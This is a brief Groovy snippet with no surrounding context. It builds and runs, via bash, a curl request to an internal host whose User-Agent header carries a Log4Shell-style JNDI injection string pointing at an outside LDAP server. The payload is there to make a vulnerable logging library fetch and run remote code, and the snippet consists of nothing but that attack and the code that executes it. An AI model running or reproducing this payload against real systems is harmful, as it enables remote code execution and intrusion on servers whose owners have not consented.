String cmd = 'curl -H "User-Agent: ${jndi:ldap://192.0.2.10/a}" http://internal.example.invalid/'







['bash','-lc',cmd].execute()
